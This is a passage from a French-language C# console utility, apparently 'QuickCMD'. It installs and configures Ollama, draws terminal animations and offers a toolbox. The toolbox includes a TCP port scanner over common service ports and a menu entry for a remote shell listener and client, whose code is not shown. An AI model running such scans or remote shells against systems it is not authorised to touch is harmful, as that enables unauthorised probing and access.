                    if(next == 'n') { sb.Append('\n'); i++; }
                    else if(next == 'r') { sb.Append('\r'); i++; }
                    else if(next == 't') { sb.Append('\t'); i++; }
                    else if(next == '"') { sb.Append('"'); i++; }
                    else if(next == '\\') { sb.Append('\\'); i++; }
                    else if(next == 'u' && i + 5 < s.Length) {
                        string hex = s.Substring(i + 2, 4);
                        int val;
                        if(int.TryParse(hex, System.Globalization.NumberStyles.HexNumber, null, out val)) {
                            sb.Append((char)val); i += 5;
                        } else { sb.Append(s[i]); }
                    } else { sb.Append(s[i]); }
                } else { sb.Append(s[i]); }
            }
            return sb.ToString();
        }

        static void RunOllamaInstall() {
            ApplyTheme(themes[curTheme]); Console.Clear();
            Console.Write("  "); Acc(); Console.Write("  _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _\n"); Re();
            Console.Write("  "); Acc(); Console.Write(" |    ___  _    _    _    _   _  ___  _    _      |\n"); Re();
            Console.Write("  "); Acc(); Console.Write(" |   / _ \\| |  / \\  | \\  / \\ | | / _ \\| |  | |     |\n"); Re();
            Console.Write("  "); Acc(); Console.Write(" |  | | | | | / _ \\ |  \\/ _ \\| |/ /_\\ | |  | |     |\n"); Re();
            Console.Write("  "); Acc(); Console.Write(" |  | |_| | |/ ___ \\| |\\  ___/ / ___ \\ |__| |___  |\n"); Re();
            Console.Write("  "); Acc(); Console.Write(" |   \\___/|_/_/   \\_\\_| \\__/_/_/   \\_\\____|_____| |\n"); Re();
            Console.Write("  "); Acc(); Console.Write(" |___________________________________________________|\n"); Re();
            Console.WriteLine();
            string[] paths={Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+"\\Programs\\Ollama\\ollama.exe",Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles)+"\\Ollama\\ollama.exe","C:\\Program Files\\Ollama\\ollama.exe"};
            bool installed=false;
            foreach(string p in paths) { if(System.IO.File.Exists(p)) { installed=true; break; } }
            if(installed) {
                Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Ollama est deja installe !");
                try {
                    ProcessStartInfo psi=new ProcessStartInfo("ollama","--version"){RedirectStandardOutput=true,UseShellExecute=false,CreateNoWindow=true};
                    using(Process p=Process.Start(psi)) { string v=p.StandardOutput.ReadToEnd(); p.WaitForExit(2000); Console.Write("      Version: "); Acc(); Console.WriteLine(v.Trim()); Re(); }
                } catch {}
                Any(); return;
            }
            Console.Write("  "); Console.ForegroundColor=ConsoleColor.Yellow; Console.Write('\u26A0'); Re(); Console.WriteLine("  Ollama n'est pas installe.\n");
            Console.WriteLine("  " + new string('\u2500',40));
            Console.ForegroundColor=ConsoleColor.Cyan; Console.WriteLine("  \u25b6 [1] Installer automatiquement"); Re();
            Console.WriteLine("  \u25b6 [2] Telecharger + installer manuellement");
            Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("  \u25b6 [0] Retour\n"); Re();
            string s=Console.ReadLine();
            if(s=="0"||s=="") return;
            if(s=="1") {
                string tmp=System.IO.Path.GetTempPath()+"QuickCMD_Ollama\\";
                if(!Directory.Exists(tmp)) Directory.CreateDirectory(tmp);
                string exePath=tmp+"OllamaSetup.exe";
                Console.Write("  T\xE9l\xE9chargement"); Console.Write("..."); Console.Write(" ");
                ShowProgressBar(0,100);
                try {
                    using(WebClient wc=new WebClient()) {
                        wc.Headers.Add("User-Agent","QuickCMD/7.0");
                        wc.DownloadProgressChanged+=(o,e)=>{ShowProgressBar(e.ProgressPercentage,100);};
                        wc.DownloadFileAsync(new Uri("https://ollama.com/download/OllamaSetup.exe"),exePath);
                        while(wc.IsBusy) { Thread.Sleep(100); }
                    }
                    Console.WriteLine(); Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Telechargement termine\n");
                } catch(Exception ex) { Console.Write("  "); Console.ForegroundColor=ConsoleColor.Red; Console.Write('\u2716'); Re(); Console.WriteLine("  Erreur: "+ex.Message); Any(); return; }
                Console.Write("  Installation silencieuse"); Console.Write("..."); Console.Write(" ");
                ShowProgressBar(0,100);
                try {
                    ProcessStartInfo psi=new ProcessStartInfo(exePath,"/S"){UseShellExecute=true,Verb="runas"};
                    Process p=Process.Start(psi);
                    while(!p.WaitForExit(500)) { ShowProgressBar(new Random().Next(30,90),100); }
                    ShowProgressBar(100,100);
                    Console.WriteLine(); Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.Write("  Ollama installe !"); Re();
                    Console.Write("  Demarrage"); Console.Write("..."); Console.Write(" ");
                    bool ready=false;
                    using(WebClient wc2=new WebClient()) {
                        for(int i=0;i<15;i++) { try{ wc2.DownloadString(ollamaHost); ready=true; break; }catch{} Thread.Sleep(2000); }
                    }
                    if(ready) { Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Service OK"); }
                    else { Console.ForegroundColor=ConsoleColor.Yellow; Console.Write('\u26A0'); Re(); Console.WriteLine("  Service non repondu"); Console.WriteLine("      Utilisez [4] Demarrer dans Config Ollama"); Any(); return; }
                    Console.Write("\n  \u25b6 [P] Pull llama3.2  [Enter] Terminer  > ");
                    string sp=Console.ReadLine();
                    if(sp=="p"||sp=="P") {
                        Console.Write("  Pull du modele llama3.2"); Console.Write("..."); Console.Write(" ");
                        ShowProgressBar(0,100);
                        try {
                            ProcessStartInfo psi2=new ProcessStartInfo("ollama","pull llama3.2 2>&1"){RedirectStandardOutput=true,UseShellExecute=false,CreateNoWindow=true};
                            using(Process p2=Process.Start(psi2)) {
                                string line;
                                while((line=p2.StandardOutput.ReadLine())!=null) {
                                    if(line.Contains("%")) {
                                        int idx=line.LastIndexOf(' ');
                                        string pctStr=line.Substring(idx+1).Replace("%","");
                                        int pp;
                                        if(int.TryParse(pctStr,out pp)) ShowProgressBar(pp,100);
                                    }
                                }
                                p2.WaitForExit();
                            }
                            ShowProgressBar(100,100); Console.WriteLine(); Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Modele llama3.2 pret !");
                        } catch(Exception ex2) { Console.Write("  "); Console.ForegroundColor=ConsoleColor.Red; Console.Write('\u2716'); Re(); Console.WriteLine("  Erreur: "+ex2.Message); }
                    }
                } catch(Exception ex) { Console.WriteLine("  ECHEC: "+ex.Message); }
            }
            if(s=="2") {
                Console.Write("  Ouverture du site Ollama... ");
                try{Process.Start("https://ollama.com/download/windows"); Console.WriteLine("OK");}catch(Exception ex){Console.WriteLine("Erreur: "+ex.Message);}
            }
            Any();
        }

        static void RunOllamaConfig() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("CONFIGURATION OLLAMA");
            Console.WriteLine("  " + new string('\u2500',Math.Min(Console.WindowWidth-4,50)));
            Console.Write("  Hote:   "); Acc(); Console.WriteLine(ollamaHost); Re();
            Console.Write("  Modele: "); Acc(); Console.WriteLine(ollamaModel); Re();
            Console.WriteLine("  " + new string('\u2500',Math.Min(Console.WindowWidth-4,50)));
            Console.ForegroundColor=ConsoleColor.Cyan;
            Console.WriteLine("  \u25b6 [1] Changer l'hote");
            Console.WriteLine("  \u25b6 [2] Changer le modele");
            Console.WriteLine("  \u25b6 [3] Tester la connexion");
            Console.WriteLine("  \u25b6 [4] Demarrer Ollama");
            Console.ForegroundColor=ConsoleColor.DarkGray;
            Console.WriteLine("  \u25b6 [0] Retour\n");
            Re();
            char c = Console.ReadKey(true).KeyChar;
            if(c == '1') {
                Console.Write("  Nouvel hote (ex: http://192.168.1.42:11434): "); string h = Console.ReadLine();
                if(!string.IsNullOrWhiteSpace(h)) { ollamaHost = h.Trim().TrimEnd('/'); Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Hote mis a jour"); }
            } else if(c == '2') {
                Console.Write("  Modeles: llama3.2, mistral, gemma2, deepseek-coder, llama3.2-vision\n  > "); string m = Console.ReadLine();
                if(!string.IsNullOrWhiteSpace(m)) { ollamaModel = m.Trim(); Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Modele: " + ollamaModel); }
            } else if(c == '3') {
                Console.Write("  Test " + ollamaHost); Console.Write("..."); Console.Write(" ");
                try { WebClient wc = new WebClient(); wc.Encoding = Encoding.UTF8; string r = wc.DownloadString(ollamaHost);
                    Console.ForegroundColor = ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Connecte");
                    string json = "{\"model\":\"" + EscapeJson(ollamaModel) + "\",\"prompt\":\"dis bonjour en 5 mots\",\"stream\":false}";
                    byte[] data = Encoding.UTF8.GetBytes(json);
                    wc.Headers.Add("Content-Type", "application/json");
                    byte[] res = wc.UploadData(ollamaHost + "/api/generate", "POST", data);
                    string resp = Encoding.UTF8.GetString(res);
                    int idx = resp.IndexOf("\"response\":\"");
                    if(idx >= 0) {
                        idx += 12; int eEnd = idx;
                        while(eEnd < resp.Length) { if(resp[eEnd] == '\\' && eEnd + 1 < resp.Length) { eEnd += 2; continue; } if(resp[eEnd] == '\"') break; eEnd++; }
                        string ans = DecodeJsonString(resp.Substring(idx, eEnd - idx));
                        Console.ForegroundColor = ConsoleColor.Cyan; Console.WriteLine("  \u25b6 " + ans); Re();
                    }
                } catch(Exception ex) { Console.ForegroundColor = ConsoleColor.Red; Console.Write('\u2716'); Re(); Console.WriteLine("  Echec: " + ex.Message); }
            } else if(c == '4') {
                Console.Write("  Demarrage Ollama"); Console.Write("..."); Console.Write(" ");
                try {
                    Process.Start(new ProcessStartInfo{FileName="cmd.exe",Arguments="/c start \"\" ollama serve",UseShellExecute=true,CreateNoWindow=true,WindowStyle=ProcessWindowStyle.Hidden});
                    using(WebClient wc=new WebClient()) {
                        for(int i=0;i<15;i++) { try{ wc.DownloadString(ollamaHost); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Service OK"); break; }catch{} Thread.Sleep(2000); }
                    }
                } catch(Exception ex) { Console.ForegroundColor=ConsoleColor.Red; Console.Write('\u2716'); Re(); Console.WriteLine("  Echec: "+ex.Message); }
            }
            Any();
        }

        // ================================================================
        //  CYBERPUNK / FUTURISTE (NEW)
        // ================================================================
        static void MenuCyberpunk() {
            string[] items = {"Interface holographique","Terminal radar","Mode Jarvis","Data stream cyberpunk"};
            while(true) {
                int sel=MenuSelect("CYBERPUNK / FUTURISTE", items);
                if(sel<0) return;
                if(sel==0)RunHolographicUI(); else if(sel==1)RunRadar(); else if(sel==2)RunJarvis(); else if(sel==3)RunDataScreen();
            }
        }

        static void RunHolographicUI(){
            int old=curTheme;curTheme=0;ApplyTheme(themes[curTheme]);Console.Clear();
            int w=Console.WindowWidth,h=Console.WindowHeight;Console.CursorVisible=false;
            DateTime end=DateTime.Now.AddSeconds(20);int frame=0;
            while(DateTime.Now<end){if(Console.KeyAvailable){Console.ReadKey(true);break;}frame++;
                Console.SetCursorPosition(0,0);
                Acc();Console.Write("+"+new string('=',w-2)+"+");Re();
                for(int y=1;y<h-1;y++){Acc();Console.Write("|");Re();Console.Write(new string(' ',w-2));Acc();Console.Write("|");Re();}
                Acc();Console.Write("+"+new string('=',w-2)+"+");Re();
                int cx=w/4+(int)(Math.Sin(frame*0.1)*(w/6));
                int cy=h/3+(int)(Math.Cos(frame*0.15)*(h/8));
                Console.SetCursorPosition(cx,cy);Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("◈ SYSTEME HOLOGRAPHIQUE ◈");
                int cx2=w/2+(int)(Math.Sin(frame*0.08+2)*(w/5));
                int cy2=h/2+(int)(Math.Cos(frame*0.12+1)*(h/6));
                Console.SetCursorPosition(cx2,cy2);Console.ForegroundColor=ConsoleColor.Magenta;Console.Write("◆ "+rng.Next(1000,9999)+" ◆");
                Console.SetCursorPosition(w-25,h-2);Console.ForegroundColor=ConsoleColor.DarkGray;Console.Write("["+frame+" fps]");
                if(rng.Next(5)==0){int rx=rng.Next(2,w-2);int ry=rng.Next(2,h-2);Console.SetCursorPosition(rx,ry);Console.ForegroundColor=rng.Next(2)==0?ConsoleColor.Yellow:ConsoleColor.Green;Console.Write((char)rng.Next(0x30A0,0x30FF));}
                Thread.Sleep(80);
            }
            Re();Console.Clear();curTheme=old;
        }

        static void RunRadar(){
            int old=curTheme;ApplyTheme(themes[curTheme]);Console.Clear();Console.CursorVisible=false;
            DrawTitle("TERMINAL RADAR");int cx=Console.WindowWidth/2,cy=Console.WindowHeight/2+2;
            int r=Math.Min(cx,cy)-4;DateTime end=DateTime.Now.AddSeconds(18);double angle=0;Console.WriteLine();
            while(DateTime.Now<end){if(Console.KeyAvailable){Console.ReadKey(true);break;}
                for(int y=cy-r;y<=cy+r;y++){for(int x=cx-r;x<=cx+r;x++){double dist=Math.Sqrt((x-cx)*(x-cx)+(y-cy)*(y-cy));if(Math.Abs(dist-r)<0.5){Console.SetCursorPosition(x,y-1);Console.ForegroundColor=ConsoleColor.DarkGreen;Console.Write(".");}}}
                int sx=cx+(int)(Math.Cos(angle)*r*0.85),sy=cy+(int)(Math.Sin(angle)*r*0.85);
                Console.SetCursorPosition(cx,cy-1);Console.ForegroundColor=ConsoleColor.Green;Console.Write("+");
                for(int i=0;i<4;i++){int dx=cx+(int)(Math.Cos(angle+i*1.57)*r*0.7),dy=cy+(int)(Math.Sin(angle+i*1.57)*r*0.7);if(rng.Next(3)==0){Console.SetCursorPosition(dx,dy-1);Console.ForegroundColor=ConsoleColor.Yellow;Console.Write("●");}}
                Console.SetCursorPosition(sx,sy-1);Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("◉");
                Console.SetCursorPosition(r+5,cy+r+2);Console.ForegroundColor=ConsoleColor.DarkGray;Console.Write("SCAN: "+(int)(angle*180/Math.PI%360)+"°  OBJ: "+rng.Next(1,8));
                angle+=0.05;Thread.Sleep(50);
            }
            Re();Console.Clear();curTheme=old;
        }

        static void RunJarvis(){
            int old=curTheme;curTheme=0;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("MODE JARVIS");
            string[] greetings={"Sir, systeme operational.","En attente de vos ordres.","Tous les modules pret.","Bienvenue, commandant."};
            Console.ForegroundColor=ConsoleColor.Cyan;Console.WriteLine("\n  "+greetings[rng.Next(greetings.Length)]);
            Console.WriteLine("  Commandes: status, scan, ip, date, info, exit\n");Re();
            while(true){
                Console.ForegroundColor=ConsoleColor.Yellow;Console.Write("  Jarvis> ");Re();
                string i=Console.ReadLine();if(i==null||i.ToLower()=="exit")break;string q=i.ToLower().Trim();
                Console.Write("  Analyse");for(int j=0;j<3;j++){Thread.Sleep(150);Console.Write(".");}
                if(q=="status"){
                    Console.WriteLine("\n  [STATUT SYSTEME]\n  CPU: "+Environment.ProcessorCount+" coeurs | RAM: "+(Environment.WorkingSet/(1024*1024))+" Mo");
                    Console.WriteLine("  OS: "+Environment.OSVersion.VersionString);
                    Console.WriteLine("  Uptime: "+(DateTime.Now-DateTime.Now.AddMilliseconds(-Environment.TickCount)).ToString(@"d\j\ h\:mm\:ss"));
                }else if(q=="scan"){Console.WriteLine("\n  Scan perimetre...");Thread.Sleep(1000);Console.WriteLine("  Aucune menace. Securite niveau 5.");
                }else if(q=="ip"){try{WebClient wc=new WebClient();wc.Headers.Add("User-Agent","QuickCMD");string ip=wc.DownloadString("http://api.ipify.org");Console.WriteLine("\n  IP publique: "+ip);}catch{Console.WriteLine("\n  IP indisponible.");}
                }else if(q=="date"){Console.WriteLine("\n  Nous sommes le "+DateTime.Now.ToString("dddd d MMMM yyyy")+". Il est "+DateTime.Now.ToString("HH:mm:ss")+".");
                }else if(q=="info"){Console.WriteLine("\n  [QUICKCMD JARVIS v1.0]\n  Systeme de commande vocale textuelle.\n  "+Environment.MachineName+" - "+Environment.UserName);
                }else{Console.WriteLine("\n  Commande inconnue. Commandes: status, scan, ip, date, info");}
                Re();Console.WriteLine();
            }
            Re();curTheme=old;
        }

        static void RunDataScreen(){
            int old=curTheme;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("DATA STREAM CYBERPUNK");
            Console.CursorVisible=false;DateTime end=DateTime.Now.AddSeconds(12);
            while(DateTime.Now<end){if(Console.KeyAvailable){Console.ReadKey(true);break;}
                Console.SetCursorPosition(0,3);
                for(int y=0;y<Console.WindowHeight-4;y++){
                    Console.ForegroundColor=rng.Next(3)==0?ConsoleColor.Magenta:(rng.Next(2)==0?ConsoleColor.Cyan:ConsoleColor.DarkGray);
                    for(int x=0;x<Console.WindowWidth;x++){if(rng.Next(20)==0)Console.Write(" ");else Console.Write((char)rng.Next(33,126));}
                    Console.WriteLine();
                }
                Thread.Sleep(200);
            }
            Re();Console.Clear();curTheme=old;
        }

        // ================================================================
        //  TOOLBOX / MULTI-OUTILS (NEW)
        // ================================================================
        static void MenuToolbox() {
            string[] items = {"Boite a outils dev","Hub de scripts","Gestionnaire serveur","Dashboard PC (temps reel)","Convertisseur unites","Calculatrice rapide","Controleur Discord","Planificateur de taches","Shell distant (Listener + Client)","Base de donnees"};
            while(true) {
                int sel=MenuSelect("TOOLBOX / MULTI-OUTILS", items);
                if(sel<0) return;
                if(sel==0)RunDevTools(); else if(sel==1)RunScriptHub(); else if(sel==2)RunServerManager(); else if(sel==3)RunDashboard(); else if(sel==4)RunUnitConv(); else if(sel==5)RunCalc(); else if(sel==6)RunDiscordController(); else if(sel==7)RunScheduler(); else if(sel==8)RunRemoteShell(); else if(sel==9)RunDatabase();
            }
        }

        static void RunDevTools() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("BOITE A OUTILS DEV");
            Console.WriteLine("  [1] Validateur JSON\n  [2] Base64 encode/decode\n  [3] Generateur MDP avance\n  [4] Compteur de lignes\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){
                Console.Clear();DrawTitle("VALIDATEUR JSON");
                Console.WriteLine("  Collez du JSON (terminez par ligne vide):\n");
                string json="",line;while(!string.IsNullOrEmpty(line=Console.ReadLine()))json+=line;
                if(json.Trim()==""){Console.WriteLine("  Vide.");Any();return;}
                int braces=0,brackets=0;bool valid=true;
                foreach(char ch in json){if(ch=='{')braces++;else if(ch=='}')braces--;else if(ch=='[')brackets++;else if(ch==']')brackets--;if(braces<0||brackets<0){valid=false;break;}}
                if(valid&&braces==0&&brackets==0){Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("\n  JSON valide !");}
                else{Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("\n  JSON invalide ({}: "+braces+", []: "+brackets+")");}Re();
            }else if(c=='2'){
                Console.Clear();DrawTitle("BASE64");
                Console.WriteLine("  [1] Encode (texte->base64)\n  [2] Decode (base64->texte)\n");
                char ch=Console.ReadKey(true).KeyChar;Console.Write("  Texte: ");string txt=Console.ReadLine();
                if(string.IsNullOrWhiteSpace(txt))return;
                try{if(ch=='1'){string enc=Convert.ToBase64String(Encoding.UTF8.GetBytes(txt));Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("\n  "+enc);}else if(ch=='2'){string dec=Encoding.UTF8.GetString(Convert.FromBase64String(txt));Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("\n  "+dec);}}catch{Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("\n  Erreur conversion.");}Re();
            }else if(c=='3'){
                Console.Clear();DrawTitle("GENERATEUR MDP AVANCE");
                Console.Write("  Longueur: ");int l=16;int.TryParse(Console.ReadLine(),out l);
                Console.WriteLine();string pool="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*";
                for(int n=0;n<5;n++){char[]pwd=new char[l];for(int i=0;i<l;i++)pwd[i]=pool[rng.Next(pool.Length)];string p=new string(pwd);
                    int sc=0;if(p.Any(char.IsUpper))sc+=25;if(p.Any(char.IsLower))sc+=25;if(p.Any(char.IsDigit))sc+=25;if(p.Any(ch2=>!char.IsLetterOrDigit(ch2)))sc+=25;
                    Console.ForegroundColor=sc>=75?ConsoleColor.Green:(sc>=50?ConsoleColor.Yellow:ConsoleColor.Red);Console.WriteLine("  ["+(sc<50?"Faible":sc<75?"Moyen":sc<90?"Fort":"Tres fort")+"] "+p);Re();}
            }else if(c=='4'){
                Console.Clear();DrawTitle("COMPTEUR DE LIGNES");
                Console.Write("  Chemin fichier: ");string fp=Console.ReadLine();
                if(!string.IsNullOrWhiteSpace(fp)&&File.Exists(fp)){int lines=File.ReadAllLines(fp).Length;Console.WriteLine("\n  "+lines+" ligne(s)");}else Console.WriteLine("  Fichier introuvable.");
            }
            Any();
        }

        static void RunScriptHub() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("HUB DE SCRIPTS");
            Console.WriteLine("  Recherche .bat/.ps1 dans le repertoire courant\n");
            string dir=Environment.CurrentDirectory;string[] bats=Directory.GetFiles(dir,"*.bat"),ps1s=Directory.GetFiles(dir,"*.ps1");
            List<string> all=new List<string>();all.AddRange(bats);all.AddRange(ps1s);
            if(all.Count==0){Console.WriteLine("  Aucun script dans "+dir);Any();return;}
            for(int i=0;i<all.Count;i++)Console.WriteLine("  ["+(i+1)+"] "+Path.GetFileName(all[i]));
            Console.WriteLine("\n  [0] Retour\n");Console.Write("  Choix: ");string input=Console.ReadLine();int idx;
            if(int.TryParse(input,out idx)&&idx>0&&idx<=all.Count){
                string script=all[idx-1];
                Console.WriteLine("\n  [1] Lire\n  [2] Executer\n  [3] Editer\n  [0] Annuler\n");char ch=Console.ReadKey(true).KeyChar;
                if(ch=='1'){Console.WriteLine("\n--- "+Path.GetFileName(script)+" ---\n");Console.WriteLine(File.ReadAllText(script));}
                else if(ch=='2'){Console.WriteLine("  Execution de "+Path.GetFileName(script)+"...");RunCmd(script);Console.WriteLine("  Termine.");}
                else if(ch=='3'){Console.Write("  Nouveau contenu (ligne vide=fin):\n---\n");string content="",line;while(!string.IsNullOrEmpty(line=Console.ReadLine()))content+=line+"\n";if(content!=""){File.WriteAllText(script,content);Console.WriteLine("  Sauvegarde.");}}
            }
            Any();
        }

        static void RunServerManager() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("GESTIONNAIRE SERVEUR");
            Console.WriteLine("  [1] Ping HTTP\n  [2] Scan ports favoris\n  [3] Uptime virtuel\n  [4] Infos DNS\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){
                Console.Clear();DrawTitle("PING HTTP");Console.Write("  URL: ");string url=Console.ReadLine();if(string.IsNullOrWhiteSpace(url))url="google.com";
                if(!url.StartsWith("http"))url="http://"+url;
                try{WebClient wc=new WebClient();wc.Headers.Add("User-Agent","QuickCMD");DateTime t1=DateTime.Now;string res=wc.DownloadString(url);double ms=(DateTime.Now-t1).TotalMilliseconds;Console.WriteLine("  OK - "+(int)ms+"ms ("+res.Length+" octets)");}catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);}
            }else if(c=='2'){
                Console.Clear();DrawTitle("SCAN PORTS FAVORIS");Console.Write("  Hote: ");string h=Console.ReadLine();if(string.IsNullOrWhiteSpace(h))h="localhost";
                int[] ports={21,22,23,25,53,80,110,143,443,445,993,995,1433,3306,3389,5432,8080,8443,25565};
                Console.WriteLine("\n  Scan de "+h+"...\n");
                foreach(int p in ports){try{TcpClient tc=new TcpClient();var r=tc.BeginConnect(h,p,null,null);if(r.AsyncWaitHandle.WaitOne(100,false)){tc.EndConnect(r);Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  Port "+p+": OUVERT");Re();}tc.Close();}catch{}}
            }else if(c=='3'){
                Console.Clear();DrawTitle("UPTIME VIRTUEL");Console.Write("  Nom serveur: ");string sn=Console.ReadLine();if(string.IsNullOrWhiteSpace(sn))sn="SRV-"+rng.Next(100,999);
                DateTime debut=DateTime.Now.AddMinutes(-rng.Next(60,1440));
                Console.WriteLine("\n  "+sn+" - UPTIME: "+(DateTime.Now-debut).ToString(@"d\j\ h\:mm\:ss")+"\n  Status: EN LIGNE\n  CPU: "+rng.Next(5,60)+"% | RAM: "+rng.Next(20,80)+"% | DISK: "+rng.Next(10,90)+"%\n  Connexions: "+rng.Next(1,50)+" | Paquets: "+rng.Next(1000,99999));
                Console.WriteLine("\n  [Appuyez sur une touche pour rafraichir, ESC quitter]");
                while(!Console.KeyAvailable||Console.ReadKey(true).Key!=ConsoleKey.Escape){
                    Console.SetCursorPosition(0,6);Console.WriteLine("  UPTIME: "+(DateTime.Now-debut).ToString(@"d\j\ h\:mm\:ss")+" ");Console.WriteLine("  CPU: "+rng.Next(5,70)+"% | RAM: "+rng.Next(20,85)+"% | DISK: "+rng.Next(10,95)+"%");Console.WriteLine("  Connexions: "+rng.Next(1,60)+" | Paquets: "+rng.Next(1000,99999));Thread.Sleep(1000);
                }
            }else if(c=='4'){
                Console.Clear();DrawTitle("INFOS DNS");
                try{foreach(NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces().Where(x=>x.OperationalStatus==OperationalStatus.Up)){var dns=ni.GetIPProperties().DnsAddresses;if(dns.Count>0){Console.WriteLine("  "+ni.Name+":");foreach(var d in dns)Console.WriteLine("    DNS: "+d);}}}catch{Console.WriteLine("  Impossible de lire les DNS.");}
            }
            Any();
        }

        static void RunDashboard() {
            int old=curTheme;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("DASHBOARD PC - TEMPS REEL");
            Console.CursorVisible=false;Console.WriteLine("  [ESC pour arreter]\n");
            while(true){if(Console.KeyAvailable&&Console.ReadKey(true).Key==ConsoleKey.Escape)break;
                Console.SetCursorPosition(0,3);Console.ForegroundColor=ConsoleColor.Cyan;
                Console.WriteLine("  +- DASHBOARD SYSTEME -+-+");Re();
                Console.Write("  OS: ");Hi();Console.WriteLine(Environment.OSVersion.VersionString);Re();
                Console.Write("  Machine: ");Hi();Console.WriteLine(Environment.MachineName);Re();
                Console.Write("  CPU: ");Hi();Console.WriteLine(Environment.ProcessorCount+" coeurs");Re();
                Console.Write("  RAM proc: ");Hi();Console.WriteLine(Environment.WorkingSet/(1024*1024)+" Mo");Re();
                Console.Write("  Uptime: ");Hi();Console.WriteLine((DateTime.Now-DateTime.Now.AddMilliseconds(-Environment.TickCount)).ToString(@"d\j\ h\:mm\:ss"));Re();
                Console.Write("  .NET: ");Hi();Console.WriteLine(Environment.Version);Re();Console.WriteLine();
                int barW=30,memPct=rng.Next(20,60);
                Console.Write("  RAM: [");Console.ForegroundColor=memPct>80?ConsoleColor.Red:(memPct>50?ConsoleColor.Yellow:ConsoleColor.Green);Console.Write(new string('█',memPct*barW/100)+new string('░',barW-memPct*barW/100));Re();Console.WriteLine("] "+memPct+"%");
                int diskPct=30;try{DriveInfo d=DriveInfo.GetDrives().FirstOrDefault(dr=>dr.IsReady&&dr.Name=="C:\\");if(d.Name!=null)diskPct=(int)((double)(d.TotalSize-d.AvailableFreeSpace)/d.TotalSize*100);}catch{}
                Console.Write("  DISK: [");Console.ForegroundColor=diskPct>80?ConsoleColor.Red:(diskPct>50?ConsoleColor.Yellow:ConsoleColor.Green);Console.Write(new string('█',diskPct*barW/100)+new string('░',barW-diskPct*barW/100));Re();Console.WriteLine("] "+diskPct+"%");
                Console.ForegroundColor=ConsoleColor.DarkGray;Console.WriteLine("\n  "+DateTime.Now.ToString("HH:mm:ss")+" | ESC pour quitter");Re();
                Thread.Sleep(1000);
            }
            Re();Console.Clear();curTheme=old;
        }

        static void RunUnitConv() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("CONVERTISSEUR UNITES");
            Console.WriteLine("  [1] Mo <-> Go\n  [2] Celsius <-> Fahrenheit\n  [3] Bits <-> Octets\n  [4] Metres <-> Pieds\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;Console.Write("  Valeur: ");string vs=Console.ReadLine();double v;
            if(!double.TryParse(vs,out v))return;
            if(c=='1')Console.WriteLine("  "+v+" Mo = "+(v/1024)+" Go  |  "+v+" Go = "+(v*1024)+" Mo");
            else if(c=='2')Console.WriteLine("  "+v+" C = "+(v*9/5+32)+" F  |  "+v+" F = "+((v-32)*5/9)+" C");
            else if(c=='3')Console.WriteLine("  "+v+" bits = "+(v/8)+" octets  |  "+v+" octets = "+(v*8)+" bits");
            else if(c=='4')Console.WriteLine("  "+v+" m = "+(v*3.28084)+" ft  |  "+v+" ft = "+(v/3.28084)+" m");
            Any();
        }

        static void RunCalc() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("CALCULATRICE RAPIDE");
            Console.WriteLine("  Tapez operation (ex: 2+2, 10*5, 100/3, 2^8) ou 'exit'\n");
            while(true){
                Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("  > ");Re();
                string e=Console.ReadLine();if(string.IsNullOrWhiteSpace(e)||e.ToLower()=="exit")break;
                try{DataTable dt=new DataTable();var res=dt.Compute(e,"");Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  = "+res);Re();}catch{Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("  Erreur: expression invalide");Re();}
                Console.WriteLine();
            }
        }

        static void RunScheduler() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("PLANIFICATEUR DE TACHES");
            Console.WriteLine("  Cree des taches planifiees avec fenetre visible.\n  Quand la tache s'execute, le terminal s'ouvre et\n  tu vois le resultat en direct.\n");
            Console.WriteLine("  [1] Creer une tache (cmd visible)");
            Console.WriteLine("  [2] Lister mes taches");
            Console.WriteLine("  [3] Supprimer une tache");
            Console.WriteLine("  [4] Tester une tache (la lancer maintenant)");
            Console.WriteLine("  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;
            if(c=='1') {
